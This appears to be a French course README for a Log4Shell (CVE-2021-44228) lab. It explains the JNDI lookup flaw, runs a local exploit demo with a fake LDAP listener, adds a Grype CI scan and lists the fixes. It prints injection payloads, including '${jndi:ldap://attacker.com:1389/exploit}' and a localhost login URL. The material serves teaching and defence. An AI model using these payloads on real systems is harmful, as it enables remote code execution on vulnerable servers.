# Log4Shell Lab — CVE-2021-44228
## Cours DevSecOps — Althea Systems

---

## Structure du projet

```
log4shell-lab/
├── app/                          # App Java vulnérable (Log4j 2.14.1)
│   ├── pom.xml                   # Dépendances Maven (version vulnérable)
│   └── src/main/java/.../        # VulnerableApp.java
├── exploit/
│   └── exploit.py                # Script Python simulant l'attaque
├── fixed/                        # App Java corrigée (Log4j 2.17.1)
│   ├── pom.xml                   # Dépendances Maven (version corrigée)
│   └── src/main/java/.../        # FixedApp.java
├── .github/workflows/
│   └── devsecops-scan.yml        # Pipeline CI/CD GitHub Actions
├── run_vulnerable.bat            # Lance l'app vulnérable
├── run_exploit.bat               # Lance l'exploit
└── run_fixed.bat                 # Lance l'app corrigée
```

---

## Prérequis

- **Java 11** : https://adoptium.net/temurin/releases/?version=11
- **Maven** : https://maven.apache.org/download.cgi
- **Python 3** : https://www.python.org/downloads/
- **Git** : https://git-scm.com/
- Compte **GitHub** (pour la pipeline CI/CD)

> Vérification : `java -version`, `mvn -version`, `python --version`

---

## Étape 1 — La vulnérabilité : Log4Shell (CVE-2021-44228)

### Qu'est-ce que Log4Shell ?

Log4Shell est une vulnérabilité critique (CVSS 10.0) découverte en décembre 2021 dans **Apache Log4j**, la bibliothèque de logging Java la plus utilisée au monde.

### Mécanisme

Log4j 2.x (avant 2.15.0) supporte des **lookups** dans les messages loggés :
- `${env:USER}` → résout la variable d'environnement USER
- `${jndi:ldap://serveur/objet}` → **fait une requête réseau LDAP**

Si un attaquant contrôle un champ loggé (username, User-Agent, etc.), il peut injecter :
```
${jndi:ldap://attacker.com:1389/exploit}
```

Log4j va alors :
1. Détecter l'expression `${jndi:...}`
2. Initier une connexion LDAP vers le serveur de l'attaquant
3. Recevoir et **exécuter** une classe Java malveillante → **RCE**

### Impact
- CVSS Score : **10.0 / 10** (critique absolu)
- Exécution de code **sans authentification**
- Victimes : Minecraft, VMware, Cisco, Apache Struts, AWS, Apple iCloud...
- Zero-day découvert le 9 décembre 2021, exploité massivement en quelques heures

---

## Étape 2 — Démonstration de l'attaque

### 2.1 Démarrer l'app vulnérable

**Terminal 1 :**
```cmd
run_vulnerable.bat
```
L'app démarre sur http://localhost:8080

### 2.2 Lancer l'exploit

**Terminal 2 :**
```cmd
run_exploit.bat
```

Le script Python va :
1. Envoyer une requête normale (comparaison)
2. Démarrer un faux serveur LDAP sur le port 1389
3. Injecter le payload `${jndi:ldap://127.0.0.1:1389/exploit}` dans le champ username
4. Capturer la connexion entrante → **preuve du vecteur RCE**

### 2.3 Résultat attendu
```
⚠️  CONNEXION REÇUE DE LA CIBLE !
Timestamp : 14:32:07.123
Source    : 127.0.0.1:PORT
→ Log4j a bien initié une connexion vers le serveur malveillant
→ Dans une vraie attaque : exécution de code distant (RCE)
```

---

## Étape 3 — Pipeline CI/CD (GitHub Actions)

### 3.1 Pousser le projet sur GitHub

```cmd
git init
git add .
git commit -m "feat: lab Log4Shell CVE-2021-44228"
git branch -M main
git remote add origin https://github.com/TON_USERNAME/log4shell-lab.git
git push -u origin main
```

### 3.2 La pipeline se déclenche automatiquement

Elle effectue :
- **Build** des deux apps (vulnérable + corrigée)
- **Scan Grype** sur chaque `pom.xml` → détection des CVEs
- **Rapport de comparaison** : CVE présente vs absente

### 3.3 Voir les résultats

GitHub → ton repo → onglet **Actions** → workflow `DevSecOps — Scan Log4Shell`

---

## Étape 4 — Correction de la faille

### Corrections appliquées

| Correction | Détail |
|---|---|
| **Log4j 2.14.1 → 2.17.1** | Patch officiel Apache — JNDI désactivé par défaut |
| **`formatMsgNoLookups=true`** | Dans `log4j2.xml` — défense en profondeur |
| **`-DLOG4J_FORMAT_MSG_NO_LOOKUPS=true`** | Variable JVM au démarrage |
| **Sanitisation des inputs** | Suppression des patterns `${...}` avant logging |
| **Validation des paramètres** | Rejet et log des payloads suspects (HTTP 400) |

### Tester l'app corrigée

```cmd
run_fixed.bat
```

Puis dans un navigateur, tester le même payload :
```
http://localhost:8081/login?username=${jndi:ldap://127.0.0.1:1389/exploit}
```

Résultat attendu :
```
⛔ Payload suspect détecté et neutralisé. Accès refusé.
```

Et **aucune connexion** sur le port 1389 → le vecteur RCE est bloqué.

---

## Résumé du barème

| Point | Réalisé |
|---|---|
| (+1) Présenter la vulnérabilité et son fonctionnement | CVE-2021-44228, mécanisme JNDI lookup, CVSS 10.0 |
| (+2) Montrer l'attaque et analyser les résultats | Script exploit.py, capture de la connexion LDAP |
| (+3) Test de sécurité dans une pipeline CI/CD | GitHub Actions + Grype, scan vulnérable vs corrigé |
| (+2) Corriger la faille | Log4j 2.17.1, sanitisation, variable JVM |
